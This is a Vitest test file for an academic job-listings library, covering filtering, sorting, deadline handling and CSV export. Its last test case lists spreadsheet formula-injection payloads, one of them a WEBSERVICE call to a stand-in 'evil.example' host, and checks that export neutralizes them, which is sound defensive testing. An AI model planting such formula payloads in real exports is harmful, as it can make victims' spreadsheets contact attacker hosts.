import { afterEach, describe, expect, it, vi } from "vitest";

import { buildJobsCsv, filterPublishedJobs } from "@/lib/job-records";
import type { JobRecord } from "@/lib/db/types";

const jobs: JobRecord[] = [
  makeJob({
    id: "job_2026_na",
    positionName: "Assistant Professor in Information Systems",
    seasonSlug: "2026",
    university: "University of Minnesota",
    region: "North America",
    type: ["Assistant Professor"],
  }),
  makeJob({
    id: "job_2026_eu",
    positionName: "Lecturer in AI",
    seasonSlug: "2026",
    university: "European Business School",
    region: "Europe",
    type: ["Teaching Faculty"],
    tenureTrack: "non_tenure_track",
  }),
  makeJob({
    id: "job_2025",
    positionName: "Open Rank Professor",
    seasonSlug: "2025",
    university: "Example University",
    region: "North America",
    type: ["Assistant Professor", "Associate Professor"],
  }),
  makeJob({
    id: "job_pending",
    positionName: "Pending Professor",
    seasonSlug: "2026",
    status: "pending",
  }),
];

describe("public job records", () => {
  afterEach(() => {
    vi.useRealTimers();
  });

  it("filters published jobs to one season before applying search filters", () => {
    expect(filterPublishedJobs(jobs, { seasonSlug: "2026", q: "professor" }).map((job) => job.id)).toEqual([
      "job_2026_na",
    ]);
  });

  it("filters season-scoped jobs by derived region and job type", () => {
    expect(
      filterPublishedJobs(jobs, {
        seasonSlug: "2026",
        regions: ["Europe"],
        types: ["Teaching Faculty"],
      }).map((job) => job.id),
    ).toEqual(["job_2026_eu"]);
  });

  it("filters season-scoped jobs by tenure track", () => {
    expect(
      filterPublishedJobs(jobs, {
        seasonSlug: "2026",
        tenureTracks: ["non_tenure_track"],
      }).map((job) => job.id),
    ).toEqual(["job_2026_eu"]);
  });

  it("sorts filtered sample records before callers apply pagination", () => {
    const sorted = filterPublishedJobs(
      [
        makeJob({ id: "unknown", postedOn: "", createdAt: "2026-07-01T00:00:00.000Z" }),
        makeJob({ id: "older", postedOn: "2026-06-01" }),
        makeJob({ id: "newer", postedOn: "2026-07-01" }),
      ],
      { sort: { key: "posted", direction: "desc" } },
    );

    expect(sorted.map((job) => job.id)).toEqual(["newer", "older", "unknown"]);
  });

  it("excludes past dated jobs while retaining today, future, and rolling deadlines", () => {
    vi.useFakeTimers();
    vi.setSystemTime(new Date("2026-08-26T23:59:59.999Z"));

    const visible = filterPublishedJobs(
      [
        makeJob({ id: "past-final", deadline: "2026-08-25" }),
        makeJob({
          id: "past-priority",
          deadline: "2026-08-24",
          deadlineIsPriority: true,
        }),
        makeJob({ id: "today", deadline: "2026-08-26" }),
        makeJob({ id: "future", deadline: "2026-08-27" }),
        makeJob({ id: "rolling", deadline: "" }),
      ],
      {
        excludePastDeadlines: true,
        sort: { key: "deadline", direction: "asc" },
      },
    );

    expect(visible.map((job) => job.id)).toEqual(["today", "future", "rolling"]);
  });

  it("ignores the past-deadline option for non-deadline sorts", () => {
    vi.useFakeTimers();
    vi.setSystemTime(new Date("2026-08-26T12:00:00.000Z"));

    const visible = filterPublishedJobs(
      [
        makeJob({ id: "past", deadline: "2026-08-25" }),
        makeJob({ id: "today", deadline: "2026-08-26" }),
        makeJob({ id: "rolling", deadline: "" }),
      ],
      {
        excludePastDeadlines: true,
        sort: { key: "added", direction: "desc" },
      },
    );

    expect(new Set(visible.map((job) => job.id))).toEqual(
      new Set(["past", "today", "rolling"]),
    );
  });

  it("exports empty valid seasons as a CSV with headers", () => {
    expect(buildJobsCsv([])).toBe(
      [
        '"Position","University","School/Department","URL","Type","Tenure Track","Deadline","Deadline Is Priority","Region","Season","Job Posted","Application URL"',
      ].join("\n"),
    );
  });

  it("exports the deadline policy and application URL", () => {
    const csv = buildJobsCsv([
      makeJob({
        postedOn: "2026-04-15",
        deadlineIsPriority: true,
        applicationUrl: "https://apply.example.edu/jobs",
      }),
    ]);

    expect(csv.split("\n")[0]).toBe(
      '"Position","University","School/Department","URL","Type","Tenure Track","Deadline","Deadline Is Priority","Region","Season","Job Posted","Application URL"',
    );
    expect(csv.split("\n")[1]).toContain(',"true","North America",');
    expect(csv.split("\n")[1]).toMatch(
      /,"2026-04-15","https:\/\/apply\.example\.edu\/jobs"$/,
    );
  });

  it.each([
    "=2+2",
    "+SUM(1,2)",
    "-10+20",
    "@SUM(1,2)",
    "\tTAB-prefixed cell",
    "\rCR-prefixed cell",
    "\nLF-prefixed cell",
    " \t=WEBSERVICE(\"https://evil.example\")",
  ])("neutralizes spreadsheet formula payload %s", (positionName) => {
    const csv = buildJobsCsv([makeJob({ positionName })]);

    expect(csv).toContain(`"'${positionName.replaceAll('"', '""')}"`);
  });
});

function makeJob(overrides: Partial<JobRecord>): JobRecord {
  return {
    id: "job",
    slug: "job-slug",
    positionName: "Assistant Professor",
    university: "Example University",
    schoolDepartment: "Information Systems",
    url: "https://example.edu/jobs",
    applicationUrl: "",
    canonicalUrl: "https://example.edu/jobs",
    type: ["Assistant Professor"],
    tenureTrack: "tenure_track",
    deadline: "",
    deadlineIsPriority: false,
    postedOn: "",
    region: "North America",
    status: "published",
    source: "test",
    seasonId: "season_2026",
    seasonSlug: "2026",
    seasonName: "2026 Job Market",
    universityId: "university_1",
    submittedBy: null,
    submitterAnonymous: false,
    approvedBy: null,
    approvedAt: null,
    createdAt: "2026-05-01T00:00:00.000Z",
    updatedAt: "2026-05-01T00:00:00.000Z",
    ...overrides,
  };
}
